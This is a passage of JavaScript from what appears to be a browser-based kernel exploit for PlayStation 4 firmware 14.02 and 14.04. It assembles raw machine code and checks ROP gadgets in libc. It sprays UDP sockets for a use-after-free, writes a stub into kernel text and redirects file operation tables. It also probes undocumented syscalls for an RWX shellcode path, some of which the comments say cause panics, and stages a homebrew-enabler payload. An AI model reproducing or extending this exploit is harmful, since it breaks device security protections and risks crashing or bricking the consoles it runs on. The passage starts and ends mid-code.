  c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
  c.hex("4d895308").hex("ffc0").hex("ebda");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function countOffRing0(k, room, ofs, list, copy) {
  if (!list.length || list.length > 256) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
  c.hex("ffc0").hex("ebde");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function teardown(k, kbase, ofs, devs, queues, room) {
  const kat = function (rva) { return plus(kbase, rva); };
  const fileOf = function (fd) { return k.read_v(plus(ofs, fd * 8)); };

  const stub = kat(PADDING + OFF_STUB);
  const dtab = kat(PADDING + OFF_DEVS);
  const qtab = kat(PADDING + OFF_QUEUES);

  say("[t] reading the padding at " + text(stub));
  const there = k.read_v(stub);
  if (!there) { say("[t] kernel text not readable at " + text(stub)); return false; }
  say("[t] it holds " + text(there));
  if ((there.low >>> 0) === (RET0 >>> 0)) {
    say("[t] the stub is already there from an earlier run");
  } else if (isZero(there)) {
    if (!k.write_v(stub, v(RET0, 0))) { say("[t] kernel text not writable"); return false; }
    const back = k.read_v(stub);
    if (!back || (back.low >>> 0) !== (RET0 >>> 0)) { say("[t] the stub did not stick"); return false; }
  } else {
    say("[t] something else is at " + text(stub) + ": " + text(there)); return false;
  }

  const clone = function (from, to, what) {
    for (let i = 0; i <= 10; i++) {
      let q = k.read_v(plus(from, i * 8));
      if (!q) { say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16)); return false; }
      if (i === 7) q = stub;
      if (!k.write_v(plus(to, i * 8), q)) { say("[t] " + what + " not writable"); return false; }
    }
    const c = k.read_v(plus(to, 0x38));
    return c !== null && same(c, stub);
  };

  const original = function (list, copy) {
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      if (f && inHeap(f)) {
        const cur = k.read_v(plus(f, 0x08));
        if (cur && inText(cur) && !same(cur, copy)) return cur;
      }
    }
    return null;
  };
  const ready = function (copy) {
    const c = k.read_v(plus(copy, 0x38));
    return c !== null && same(c, stub);
  };
  const rehang = function (list, from, copy) {
    let moved = 0;
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (cur && same(cur, copy)) moved++;
      else if (cur && from && same(cur, from) && k.write_v(plus(f, 0x08), copy)) moved++;
    }
    return moved;
  };

  say("[t] looking for the device table across " + devs.length + " handles");
  const devOps = original(devs, dtab);
  if (devOps) {
    if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
  } else if (!ready(dtab)) {
    say("[t] no device table to copy -- nothing done"); return false;
  }
  let moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
  if (moved === null) { say("[t] rehanging one at a time"); moved = rehang(devs, devOps, dtab); }
  say("[t] " + moved + " of " + devs.length + " handles on the copy");

  let movedq = 0;
  if (queues && queues.length) {
    const qOps = original(queues, qtab);
    if (qOps && !same(qOps, devOps || qtab)) {
      if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
    } else if (ready(qtab)) movedq = queues.length;
  }
  say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");

  let notes = 0;
  for (let i = 0; queues && i < queues.length; i++) {
    const f = fileOf(queues[i]);
    if (!f || !inHeap(f)) continue;
    const kq = k.read_v(f);
    if (!kq || !inHeap(kq)) continue;
    const w = k.read_v(plus(kq, 0xa0));
    if (!w) continue;
    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, reasons: [] };
  const no = function (why) { out.reasons.push(why); };

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  for (let i = 0; i < PROBE_NODES.length; i++) {
    const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (fd >= 0) { node = PROBE_NODES[i]; break; }
  }
  out.probeNode = node;
  if (!node) no("no usable device node for the probe descriptor");

  const held = [];
  if (!_is1404) {
    // 14.02: gate on dipsw clone-hold (take() used APM path)
    for (let i = 0; i < 20; i++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd < 0) break;
      held.push(fd);
    }
    out.apm = held.length ? (held.length + " clones held") : ("refused, errno " + host().errno());
    if (!held.length) no("/dev/dipsw cannot be opened in this sandbox");
  } else {
    // 14.04: take() uses pipe+dup UAF — dipsw not needed
    out.apm = "skipped (14.04 pipe-based path)";
    say("[probe] 14.04: skipping dipsw clone-hold check — pipe+dup UAF path");
  }

  // dipsw has no numbered unit nodes; verify we can open the base path 3+ times.
  let multiOpen = 0;
  const multiTemps = [];
  if (!_is1404) {
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiOpen++; multiTemps.push(fd); }
      else break;
    }
    for (let i = 0; i < multiTemps.length; i++) sc(S.close, multiTemps[i]);
  } else {
    multiOpen = 4; // pipe-based path doesn't need dipsw multi-open
  }
  out.units = multiOpen;
  out.unitList = multiOpen >= 3 ? ("base-path x" + multiOpen) : ("only " + multiOpen);
  out.unitRefused = multiOpen >= 3 ? "-" : ("multi-open failed at " + multiOpen);
  if (multiOpen < 3) no("only " + multiOpen + " simultaneous dipsw opens (need 3+)");

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const fertig = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { fertig.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { fertig.length = 0; break; }
      }
      if (fertig.length) {
        host().runPrepared(fertig[0]);
        t0 = performance.now();
        for (let i = 0; i < fertig.length; i++) host().runPrepared(fertig[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + fertig.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  say("probe libc   " + out.libc);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe apm    " + out.apm + ", node " + out.probeNode);
  say("probe units  " + out.units + " open: " + out.unitList);
  say("probe refused " + out.unitRefused);
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  say("probe SHOTS  " + out.units + " units, a run needs 3");
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  STATE.retry = false;
  const ua = navigator.userAgent || "";
  say("[ua] " + ua.slice(0, 120));
  const is1402raw = /PlayStation\s+4[\/ ]14\.02(?![0-9])/i.test(ua);
  const is1404raw = /PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(ua);
  // #fw1404 in URL hash forces 14.04 K offsets regardless of UA
  const forceFw1404 = (typeof location !== "undefined" && location.hash && location.hash.indexOf("fw1404") !== -1);
  const is1404 = is1404raw || forceFw1404;
  const is1402 = is1402raw && !forceFw1404;
  _is1404 = is1404; // expose to module-scope helpers (loadPayload size guard)
  if (is1404) {
    say("Akatsuki KERNEL PORT v4: FW 14.04 — K offsets + PATCHES + BOOTSTRAP from afterglow-web (VERIFIED), swap_rbp=0x0a81478" + (forceFw1404 ? " [HASH-OVERRIDE]" : ""));
    Object.assign(K, K_1404);
    BOOTSTRAP = BOOTSTRAP_1404;
  } else if (is1402) {
    say("Akatsuki KERNEL PORT v3: HEN184 FW 14.02; clean-kernel 15-site byte guard");
  } else {
    say("[preflight] Unsupported user agent; refusing to run exploit");
    return false;
  }
  // run22: at sprays=48 total memory is ~66MB -- post-escape loadPayload fetch is safe.
  // No pre-fetch needed. 14.04 fetches hen1404.bin inside loadPayload after uid=0.
  // 14.02: preflight fetch as before (unchanged path).
  let preflightHen = null;
  if (!is1404) {
    const henBin14 = "hen1402_184.bin";
    preflightHen = await fetchBytes(henBin14, "preflight");
    if (!preflightHen || !preflightHen.length) {
      say("[preflight] HEN bin missing (tried " + henBin14 + "); no kernel operations performed");
      return false;
    }
    if (preflightHen.length !== 764096) {
      say("[preflight] hen1402_184.bin wrong size " + preflightHen.length + " (expected 764096); no kernel operations performed");
      return false;
    }
    if (preflightHen[0] !== 0xE9) {
      say("[preflight] HEN bin does not start with jmp (0xE9); not a raw payload, refusing");
      return false;
    }
    say("[preflight] HEN bin OK (" + preflightHen.length + " bytes, " + henBin14 + ")");
  } else {
    say("[22] 14.04: kernel ops starting -- HEN fetch deferred to post-escape (sprays=48, ~66MB budget)");
  }
  say("[17a] hen-block-done -- probe section starting");

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");
  say("[17b] pin-ok core=" + pin.core + " -- gadget scan starting");

  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

    // --- /proc kcore probe (14.04: /dev kqueue dead; test procfs kernel access) ---
  if (is1404) {
    const kcore_paths = ["/proc/kcore", "/proc/0/mem", "/proc/1/mem", "/proc/self/mem", "/proc/curproc/mem"];
    const readBuf = alloc(64);
    for (let _pi = 0; _pi < kcore_paths.length; _pi++) {
      const _p = kcore_paths[_pi];
      const _fd = sc(S.open, cstr(_p).at, 0).i32;
      if (_fd >= 0) {
        wipe(readBuf, 64);
        const _rv = sc(S.read, _fd, readBuf.at, 64).i32;
        let _hex = "";
        for (let _i = 0; _i < Math.min(_rv, 16) && _rv > 0; _i++)
          _hex += ("0" + readBuf.u8[_i].toString(16)).slice(-2);
        say("[kcore] " + _p + " open=YES fd=" + _fd + " read=" + _rv + " bytes=[" + _hex + "]");
        sc(S.close, _fd);
      } else {
        say("[kcore] " + _p + " open=NO e=" + host().errno());
      }
    }
  }

    // --- syscall surface probe (14.04: jitshm/blockpool/ipmimgr reachability) ---
    // Single-pass libkernel stub scan for all probe syscalls.
    // Hoists host().p outside the loop to avoid 655k host() calls.
    if (is1404) { try {
      const _sp = host().p;
      const _lk = host().libkernelBase;
      // Probe set: [syscall_number, label]
      const _probeNums = [533, 622, 629, 653, 547];
      const _probeStubs = {};
      if (_lk) {
        const _limit = 0x8000; // 32 KB; seedStubs covers ~10 KB; plenty of margin
        for (let _o = 0; _o < _limit; _o += 16) {
          const _q = _sp.read8(_lk.add32(_o));
          if ((_q.low & 0x00ffffff) !== 0xc0c748) continue;
          if ((_q.hi >>> 24) !== 0x49) continue;
          const _n = ((_q.low >>> 24) | ((_q.hi & 0x00ffffff) << 8)) >>> 0;
          for (let _pi = 0; _pi < _probeNums.length; _pi++) {
            if (_n === _probeNums[_pi] && !_probeStubs[_n]) {
              _probeStubs[_n] = _lk.add32(_o);
              STATE.stubs[_n] = _lk.add32(_o);
            }
          }
          // early exit once all probe stubs found
          let _fc = 0; for (let _pi = 0; _pi < _probeNums.length; _pi++) { if (_probeStubs[_probeNums[_pi]]) _fc++; }
          if (_fc === _probeNums.length) break;
        }
      }
      const _scanSummary = "[surf] stub-scan done: " + _probeNums.map(function(n){
        return n + "=" + (_probeStubs[n] ? "found" : "missing");
      }).join(" ");
      say(_scanSummary);
      STATE.surfLines = [_scanSummary];

      // jitshm_create(533): RWX allocator. fd>=0 means shellcode without UAF.
      if (_probeStubs[533]) { try {
        const _jname = cstr("jit0");
        let _jfd = host().callAddr(_probeStubs[533], [_jname.at, 0x10000, 0]).i32;
        const _jLine1 = "[surf] jitshm_create(533) name='jit0' fd=" + _jfd + " e=" + host().errno();
        say(_jLine1); if (STATE.surfLines) STATE.surfLines.push(_jLine1);
        if (_jfd < 0) {
          _jfd = host().callAddr(_probeStubs[533], [0, 0x10000, 0]).i32;
          const _jLine2 = "[surf] jitshm_create(533) name=NULL fd=" + _jfd + " e=" + host().errno();
          say(_jLine2); if (STATE.surfLines) STATE.surfLines.push(_jLine2);
        }
        if (_jfd >= 0) {
          const _jm = sc(S.mmap, 0, 0x10000, 7, 1, _jfd, 0);
          const _jLine3 = "[surf] jitshm mmap va=0x" + (_jm.lo >>> 0).toString(16) + " e=" + host().errno();
          say(_jLine3); if (STATE.surfLines) STATE.surfLines.push(_jLine3);
          sc(S.close, _jfd);
        }
      } catch(e) { say("[surf] jitshm ex: " + e.message); } }

      // ipmimgr_call(622): 44 panic sites, op=arg0 switch
      if (_probeStubs[622]) { try {
        const _r0 = host().callAddr(_probeStubs[622], [0, 0, 0, 0, 0]).i32;
        say("[surf] ipmimgr_call(622) op=0 ret=" + _r0 + " e=" + host().errno());
        const _r1 = host().callAddr(_probeStubs[622], [1, 0, 0, 0, 0]).i32;
        say("[surf] ipmimgr_call(622) op=1 ret=" + _r1 + " e=" + host().errno());
      } catch(e) { say("[surf] ipmimgr ex: " + e.message); } }

      // physhm_open(629): type=0xb triggers "wrong memory type" panic
      if (_probeStubs[629]) { try {
        const _pa = alloc(32); wipe(_pa, 32);
        _pa.dv.setUint32(0, 0xb, true);
        const _pr = host().callAddr(_probeStubs[629], [_pa.at, 0x10000, 0]).i32;
        say("[surf] physhm_open(629) type=0xb ret=" + _pr + " e=" + host().errno());
      } catch(e) { say("[surf] physhm ex: " + e.message); } }

      // blockpool_open(653): Sony DMEM pool, never swept
      if (_probeStubs[653]) { try {
        const _br = host().callAddr(_probeStubs[653], [0, 0, 0]).i32;
        say("[surf] blockpool_open(653) ret=" + _br + " e=" + host().errno());
      } catch(e) { say("[surf] blockpool ex: " + e.message); } }

      // query_memory_protection(547)
      if (_probeStubs[547]) { try {
        const _qr = host().callAddr(_probeStubs[547], [0, 0, 0, 0]).i32;
        say("[surf] query_memory_protection(547) ret=" + _qr + " e=" + host().errno());
      } catch(e) { say("[surf] vmquery ex: " + e.message); } }

    } catch(e) { say("[surf] probe exception: " + e.message); } }
    // --- direct PS4 syscall probe (bypass stub scan) ---
    // jitshm_create(533): name, size, flags — returns fd for RWX mapping
    if (is1404) { try {
      const _jname = cstr("jit0");
      let _dj = sc(533, _jname.at, 0x10000, 0).i32;
      say("[direct] sc(533) jitshm fd=" + _dj + " e=" + host().errno());
      if (_dj < 0) {
        _dj = sc(533, 0, 0x10000, 0).i32;
        say("[direct] sc(533) jitshm(null) fd=" + _dj + " e=" + host().errno());
      }
      if (_dj >= 0) {
        const _jmm = sc(S.mmap, 0, 0x10000, 7, 1, _dj, 0); // PROT_RWX MAP_SHARED
        const _jva = _jmm.lo >>> 0;
        say("[direct] jitshm mmap va=0x"+_jva.toString(16)+" e="+host().errno());
        if (_jva !== 0xffffffff) {
          say("[direct] *** RWX MAPPED — jit shellcode path open");
        }
        sc(S.close, _dj);
      }
    } catch(e) { say("[direct] jitshm ex: " + e.message); } }

    // physhm_open(629): struct{type:u32,...}, size, flags
    if (is1404) { try {
      for (let _pt = 0; _pt <= 2; _pt++) {
        const _pa = alloc(32); wipe(_pa, 32);
        _pa.dv.setUint32(0, _pt, true);
        const _pfd = sc(629, _pa.at, 0x10000, 0).i32;
        say("[direct] sc(629) physhm type=" + _pt + " fd=" + _pfd + " e=" + host().errno());
        if (_pfd >= 0) { sc(S.close, _pfd); break; }
        if (host().errno() !== 22 && host().errno() !== 1) break; // stop on unexpected errno
      }
    } catch(e) { say("[direct] physhm ex: " + e.message); } }

    // blockpool_open(653)
    if (is1404) { try {
      const _bfd = sc(653, 0, 0, 0).i32;
      say("[direct] sc(653) blockpool fd=" + _bfd + " e=" + host().errno());
      if (_bfd >= 0) sc(S.close, _bfd);
    } catch(e) { say("[direct] blockpool ex: " + e.message); } }

    // ipmimgr_call(622): op, a, b, c, d
    if (is1404) { try {
      const _imr = sc(622, 0, 0, 0, 0, 0).i32;
      say("[direct] sc(622) ipmimgr op=0 rv=" + _imr + " e=" + host().errno());
    } catch(e) { say("[direct] ipmimgr ex: " + e.message); } }

    // Extended libkernel stub scan: 256 KB, no byte-7 filter
    // The 0x49 byte-7 check may be wrong for 14.04's libkernel layout.
    if (is1404) { try {
      const _sp2 = host().p;
      const _lk2 = host().libkernelBase;
      if (_lk2) {
        const _ext_limit = 0x40000; // 256 KB
        const _ext_probes = [533, 622, 629, 653, 654, 655, 656, 657, 547, 658, 659, 660, 661, 662, 663, 664, 665, 666, 667, 668, 669, 670];
        const _extFound = {};
        for (let _o = 0; _o < _ext_limit; _o += 4) {
          const _q = _sp2.read8(_lk2.add32(_o));
          if ((_q.low & 0x00ffffff) !== 0xc0c748) continue;
          const _n = ((_q.low >>> 24) | ((_q.hi & 0x00ffffff) << 8)) >>> 0;
          if (_n >= 400 && _n <= 700) { // plausible PS4 syscall range
            for (let _pi = 0; _pi < _ext_probes.length; _pi++) {
              if (_n === _ext_probes[_pi] && !_extFound[_n]) {
                _extFound[_n] = _o;
              }
            }
          }
        }
        say("[surf] ext-scan 256k: " + _ext_probes.map(function(n){
          return n + "=" + (_extFound[n] !== undefined ? "0x"+_extFound[n].toString(16) : "missing");
        }).join(" "));
        // also dump the byte-7 value for each found stub so we can fix the pattern
        for (let _pi = 0; _pi < _ext_probes.length; _pi++) {
          const _n2 = _ext_probes[_pi];
          if (_extFound[_n2] !== undefined) {
            const _q2 = _sp2.read8(_lk2.add32(_extFound[_n2]));
            const _b7 = (_q2.hi >>> 24) & 0xff;
            say("[surf] stub "+_n2+" byte7=0x"+_b7.toString(16));
          }
        }
        // ext-scan: call each found stub and push results to STATE.surfLines
        // so they appear in surf-recap at the bottom regardless of scroll position
        if (STATE.surfLines === undefined) STATE.surfLines = [];
        const _extSummary = "[surf-ext] stubs: " + _ext_probes.map(function(n){
          return n + "=" + (_extFound[n] !== undefined ? "0x"+_extFound[n].toString(16) : "missing");
        }).join(" ");
        say(_extSummary); STATE.surfLines.push(_extSummary);

        // 533 jitshm_create — RWX allocator; fd>=0 means shellcode without UAF
        if (_extFound[533] !== undefined) { try {
          const _jsa = _lk2.add32(_extFound[533]);
          const _jname = cstr("jit0");
          let _jsfd = host().callAddr(_jsa, [_jname.at, 0x10000, 0]).i32;
          const _jsl1 = "[surf-ext] jitshm(533) name=jit0 fd=" + _jsfd + " e=" + host().errno();
          say(_jsl1); STATE.surfLines.push(_jsl1);
          if (_jsfd < 0) {
            _jsfd = host().callAddr(_jsa, [0, 0x10000, 0]).i32;
            const _jsl2 = "[surf-ext] jitshm(533) name=null fd=" + _jsfd + " e=" + host().errno();
            say(_jsl2); STATE.surfLines.push(_jsl2);
          }
          if (_jsfd >= 0) {
            const _jmm = sc(S.mmap, 0, 0x10000, 7, 1, _jsfd, 0);
            const _jva = _jmm.lo >>> 0;
            const _jsl3 = "[surf-ext] jitshm mmap va=0x" + _jva.toString(16) + " e=" + host().errno();
            say(_jsl3); STATE.surfLines.push(_jsl3);
            if (_jva !== 0xffffffff) {
              const _jsl4 = "[surf-ext] *** RWX PAGE va=0x" + _jva.toString(16) + " — shellcode path OPEN";
              say(_jsl4); STATE.surfLines.push(_jsl4);
            }
            sc(S.close, _jsfd);
          }
        } catch(_jse) {
          const _jsl = "[surf-ext] jitshm ex: " + _jse.message;
          say(_jsl); STATE.surfLines.push(_jsl);
        } }

        // 622 ipmimgr_call — 44 panic sites, op=arg0
        if (_extFound[622] !== undefined) { try {
          const _imsa = _lk2.add32(_extFound[622]);
          const _imr = host().callAddr(_imsa, [0, 0, 0, 0, 0]).i32;
          const _iml = "[surf-ext] ipmimgr(622) op=0 rv=" + _imr + " e=" + host().errno();
          say(_iml); STATE.surfLines.push(_iml);
        } catch(_ime) { say("[surf-ext] ipmimgr ex: " + _ime.message); } }

        // 629 physhm_open — type=0xb triggers wrong-mem-type panic
        if (_extFound[629] !== undefined) { try {
          const _phsa = _lk2.add32(_extFound[629]);
          const _ppa = alloc(32); wipe(_ppa, 32);
          _ppa.dv.setUint32(0, 0xb, true);
          const _ppr = host().callAddr(_phsa, [_ppa.at, 0x10000, 0]).i32;
          const _ppl = "[surf-ext] physhm(629) type=0xb rv=" + _ppr + " e=" + host().errno();
          say(_ppl); STATE.surfLines.push(_ppl);
        } catch(_ppe) { say("[surf-ext] physhm ex: " + _ppe.message); } }

        // 653-657 blockpool: confirmed dead run15 -- pool empty, sc656=EPERM. stubs only.
        if (_extFound[653] !== undefined) {
          if (_extFound[654] !== undefined) STATE.stubs[654] = _lk2.add32(_extFound[654]);
          if (_extFound[655] !== undefined) STATE.stubs[655] = _lk2.add32(_extFound[655]);
          if (_extFound[656] !== undefined) STATE.stubs[656] = _lk2.add32(_extFound[656]);
          if (_extFound[657] !== undefined) STATE.stubs[657] = _lk2.add32(_extFound[657]);
        }

        // --- run16: blockpool variants 658-670, physhm fix, vmquery fix, /dev/mem ---

        // A) blockpool variant syscall scan (move/protect/recreate found in kdump strings)
        const _bp653 = STATE.stubs[653] || (_extFound[653] !== undefined ? _lk2.add32(_extFound[653]) : null);
        if (_bp653) { try {
          const _bp16open = _bp653;
          const _bp16names = {658:'bpmove',659:'bpprotect',660:'bptprot',661:'bprecreate',
                              662:'bp662',663:'bp663',664:'bp664',665:'bp665',666:'bp666',
                              667:'bp667',668:'bp668',669:'bp669',670:'bp670'};
          const _bp16list = [658,659,660,661,662,663,664,665,666,667,668,669,670];
          for (const _scn of _bp16list) {
            if (_extFound[_scn] === undefined) continue;
            STATE.stubs[_scn] = _lk2.add32(_extFound[_scn]);
            const _nm = _bp16names[_scn] || ('sc'+_scn);
            STATE.surfLines.push("[bp16] stub found: " + _nm + "(" + _scn + ") off=0x" + _extFound[_scn].toString(16));
            const _bfd = host().callAddr(_bp16open, [0, 0, 0]).i32;
            if (_bfd < 0) { STATE.surfLines.push("[bp16] open fail for " + _nm); continue; }
            const _br = sc(_scn, _bfd, 0x1000, 0x10000003|0, 0).i32;
            STATE.surfLines.push("[bp16] " + _nm + " rv=" + _br + " e=" + host().errno());
            sc(S.close, _bfd);
          }
        } catch(_e16) { STATE.surfLines.push("[bp16] ex: " + _e16.message); } }

        // B) physhm(629) run16 fix
        // prev: struct-based (ptr, 0x200000, 0) types 0-3 all EINVAL
        // try: 1-arg (direct type int), 2-arg (type, size), struct with size in struct[8]
        const _phsa3 = STATE.stubs[629] || (_extFound[629] !== undefined ? _lk2.add32(_extFound[629]) : null);
        if (_phsa3) { try {
          // B1: 1-arg: physhm(type) — maybe wrapper takes just type
          let _ph16ok = false;
          for (let _t1 = 0; _t1 <= 7 && !_ph16ok; _t1++) {
            const _r1 = host().callAddr(_phsa3, [_t1]).i32;
            const _e1 = host().errno();
            STATE.surfLines.push("[ph16] 1arg t=" + _t1 + " rv=" + _r1 + " e=" + _e1);
            if (_r1 >= 0) { sc(S.close, _r1); _ph16ok = true; }
          }
          // B2: 2-arg: physhm(type, size)
          if (!_ph16ok) {
            for (const _tp2 of [0, 1, 2, 3]) {
              for (const _sz2 of [0x1000, 0x200000]) {
                const _r2 = host().callAddr(_phsa3, [_tp2, _sz2]).i32;
                const _e2 = host().errno();
                STATE.surfLines.push("[ph16] 2arg t=" + _tp2 + " sz=0x" + _sz2.toString(16) + " rv=" + _r2 + " e=" + _e2);
                if (_r2 >= 0) { sc(S.close, _r2); _ph16ok = true; break; }
              }
              if (_ph16ok) break;
            }
          }
          // B3: struct with size field populated at offset 8 (maybe: {type, pad, phys_off, size})
          if (!_ph16ok) {
            for (let _tp3 = 0; _tp3 <= 3 && !_ph16ok; _tp3++) {
              const _sp3 = alloc(32); wipe(_sp3, 32);
              _sp3.dv.setUint32(0, _tp3, true);    // type
              _sp3.dv.setUint32(4, 0, true);        // pad
              // offset 8 = phys_offset (leave 0), offset 16 = size lo-word
              _sp3.dv.setUint32(16, 0x200000, true);
              const _r3 = host().callAddr(_phsa3, [_sp3.at, 0x200000, 0]).i32;
              const _e3 = host().errno();
              STATE.surfLines.push("[ph16] struct3 t=" + _tp3 + " rv=" + _r3 + " e=" + _e3);
              if (_r3 >= 0) { sc(S.close, _r3); _ph16ok = true; }
            }
          }
        } catch(_e629) { STATE.surfLines.push("[ph16] physhm ex: " + _e629.message); } }

        // C) vmquery(547) run16 fix
        // PS4 sceKernelVirtualQuery(addr, flags, &SceKernelVirtualQueryInfo, infoSize)
        // SceKernelVirtualQueryInfo: 3×ptr(24) + 6×u32(24) + name[32] = ~0x54, padded 0x58
        // prev: passed flags=0x1000 (should be 0), infoSize=0 (should be struct size)
        const _vqsa3 = STATE.stubs[547] || (_extFound[547] !== undefined ? _lk2.add32(_extFound[547]) : null);
        if (_vqsa3) { try {
          let _vq16ok = false;
          for (const _vsz of [0x50, 0x54, 0x58, 0x60]) {
            const _vb = alloc(_vsz + 8); wipe(_vb, _vsz + 8);
            // (addr, flags=0, &info, infoSize)
            const _vr = host().callAddr(_vqsa3, [_lk2, 0, _vb.at, _vsz]).i32;
            const _ve = host().errno();
